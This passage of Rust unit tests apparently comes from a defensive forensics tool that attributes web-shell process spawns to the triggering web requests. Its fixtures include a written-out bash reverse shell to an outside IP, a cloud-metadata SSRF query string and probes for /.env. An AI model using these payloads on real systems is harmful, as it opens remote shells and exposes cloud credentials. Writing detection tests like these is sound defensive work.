        assert_eq!(blocked.status, FrontDoorStatus::NoCausalWebMatch);
    }

    #[test]
    fn unblocked_404_scanners_are_never_blamed() {
        let t0 = 1_798_020_000_000i64;
        let chain = webshell_chain(t0);
        // A dense scanner is close in time to every spawn by accident.
        let web: Vec<WebFrontDoorEvent> = (0..80)
            .map(|i| {
                mk_web(&format!("scan-{i}"), t0 - 1_000 + i * 200, "shop.corp.example", "POST", &format!("/probe{i}.php"), "91.240.118.10", 404, 1, 14, false)
            })
            .collect();
        let attr = attribute_web_front_door("web-shop-07", &chain, &web, &[], &[]);
        assert_ne!(attr.status, FrontDoorStatus::Attributed, "{}", attr.evidence_summary);
        assert!(attr.attacker_ips.is_empty());
    }

    #[test]
    fn slow_error_response_never_overrides_an_ambiguous_result() {
        let t0 = 1_798_020_000_000i64;
        let chain = analyze_edr_process_chain(&[
            mk_proc("e1", t0, 9000, 2001, "bash", "java", "bash -c 'bash -i >& /dev/tcp/54.210.10.5/4444 0>&1'", "tomcat", true),
            mk_proc("e2", t0 + 1000, 9001, 9000, "whoami", "bash", "whoami", "tomcat", true),
            mk_proc("e3", t0 + 2500, 9002, 9000, "hostname", "bash", "hostname", "tomcat", true),
        ]);
        let logins: Vec<WebFrontDoorEvent> = (0..3)
            .map(|i| {
                mk_web(&format!("u{i}"), t0 - 200 - i * 50, "shop.corp.example", "POST", "/login", &format!("203.0.113.{}", 10 + i), 200, 1, 55, true)
            })
            .collect();
        for (path, code) in [("/.env", 404u16), ("/api/items", 429), ("/admin.php", 403), ("/old-page", 404)] {
            let mut web = logins.clone();
            web.push(mk_web("slow", t0 - 150, "shop.corp.example", "GET", path, "91.240.118.10", code, 1, 1_800, false));
            let attr = attribute_web_front_door("web-shop-07", &chain, &web, &[], &[]);
            assert_eq!(attr.status, FrontDoorStatus::Ambiguous, "{path} {code}: {}", attr.evidence_summary);
            assert!(attr.attacker_ips.is_empty());
            assert!(attr.ambiguous_candidates.iter().all(|c| c.client_ip != "91.240.118.10"));
        }
    }

    #[test]
    fn stray_and_repeated_404s_are_never_phase_locked() {
        let t0 = 1_798_020_000_000i64;
        // Two spawns close together: one stray 404 is near both.
        let clustered = analyze_edr_process_chain(&[
            mk_proc("e1", t0, 8000, 2001, "sh", "php-fpm8.2", "sh -c whoami", "www-data", true),
            mk_proc("e2", t0 + 900, 8010, 2001, "sh", "php-fpm8.2", "sh -c hostname", "www-data", true),
        ]);
        assert_eq!(clustered.kind, EdrBreachKind::WebWorkerRce);
        let stray = [mk_web("icon", t0 - 150, "shop.corp.example", "GET", "/apple-touch-icon.png", "203.0.113.7", 404, 1, 12, false)];
        // A missing asset requested by several users, one near each spawn.
        let spread = webshell_chain(t0);
        let asset: Vec<WebFrontDoorEvent> = [0i64, 5_200, 13_400]
            .iter()
            .enumerate()
            .map(|(i, at)| {
                mk_web(&format!("js{i}"), t0 + at - 180, "shop.corp.example", "GET", "/missing.js", &format!("203.0.113.{}", 20 + i), 404, 1, 12, false)
            })
            .collect();
        // One user: a normal page near the first spawn, a missing icon near the second.
        let mixed = [
            mk_web("page", t0 - 150, "shop.corp.example", "GET", "/", "203.0.113.7", 200, 1, 40, true),
            mk_web("icon", t0 + 5_050, "shop.corp.example", "GET", "/apple-touch-icon.png", "203.0.113.7", 404, 1, 12, false),
        ];
        for (name, chain, web) in [
            ("stray", &clustered, &stray[..]),
            ("asset", &spread, &asset[..]),
            ("mixed", &spread, &mixed[..]),
        ] {
            let attr = attribute_web_front_door("web-shop-07", chain, web, &[], &[]);
            assert_ne!(attr.status, FrontDoorStatus::Attributed, "{name}: {}", attr.evidence_summary);
            assert!(attr.attacker_ips.is_empty(), "{name}");
        }
    }

    #[test]
    fn error_response_sharing_only_a_common_word_with_the_callback_is_not_blamed() {
        let t0 = 1_798_020_000_000i64;
        let mut chain = webshell_chain(t0);
        chain.callback_targets = vec!["metadata.google.internal".into()];
        let near = mk_web("docs", t0 - 150, "shop.corp.example", "GET", "/docs/metadata", "203.0.113.7", 404, 1, 12, false);
        let attr = attribute_web_front_door("web-shop-07", &chain, &[near.clone()], &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::NoCausalWebMatch, "{}", attr.evidence_summary);
        let mut real = near;
        real.query_string = "u=http://metadata.google.internal/computeMetadata/v1/".into();
        let attr = attribute_web_front_door("web-shop-07", &chain, &[real], &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::Attributed, "{}", attr.evidence_summary);
    }

    #[test]
    fn error_status_webshell_with_a_callback_on_a_later_spawn_is_attributed() {
        let t0 = 1_798_020_000_000i64;
        let chain = analyze_edr_process_chain(&[
            mk_proc("e1", t0, 8000, 2001, "sh", "php-fpm8.2", "sh -c whoami", "www-data", true),
            mk_proc("e2", t0 + 8_000, 8010, 2001, "sh", "php-fpm8.2", "sh -c hostname", "www-data", true),
            mk_proc("e3", t0 + 40_000, 8020, 2001, "sh", "php-fpm8.2", "sh -c id", "www-data", true),
        ]);
        assert_eq!(chain.shell_spawns.len(), 3);
        let web: Vec<WebFrontDoorEvent> = [0i64, 8_000, 40_000]
            .iter()
            .enumerate()
            .map(|(i, at)| {
                mk_web(&format!("atk{i}"), t0 + at - 200, "shop.corp.example", "POST", "/uploads/avatar.php", "73.100.1.10", 404, 1, 260, false)
            })
            .collect();
        let run = |at: i64| {
            let net = [EdrOutboundNetEvent {
                event_time_ms: t0 + at,
                host: "web-shop-07".into(),
                dst_ip: "73.100.1.10".into(),
                dst_port: 4444,
                dst_asn: None,
                process_name: "sh".into(),
                pid: Some(8020),
                is_novel: true,
            }];
            attribute_web_front_door("web-shop-07", &chain, &web, &[], &net)
        };
        // Just after the third spawn, and at both edges of a spawn's window.
        for at in [40_300, 55_000, 25_000, -15_000] {
            let attr = run(at);
            assert_eq!(attr.status, FrontDoorStatus::Attributed, "{at}: {}", attr.evidence_summary);
            assert_eq!(attr.attacker_ips, vec!["73.100.1.10"]);
        }
        // More than 15 s from every spawn: before, between and after them.
        for at in [-15_001, 23_001, 24_999, 55_001] {
            let attr = run(at);
            assert_eq!(attr.status, FrontDoorStatus::NoCausalWebMatch, "{at}: {}", attr.evidence_summary);
        }
    }
}
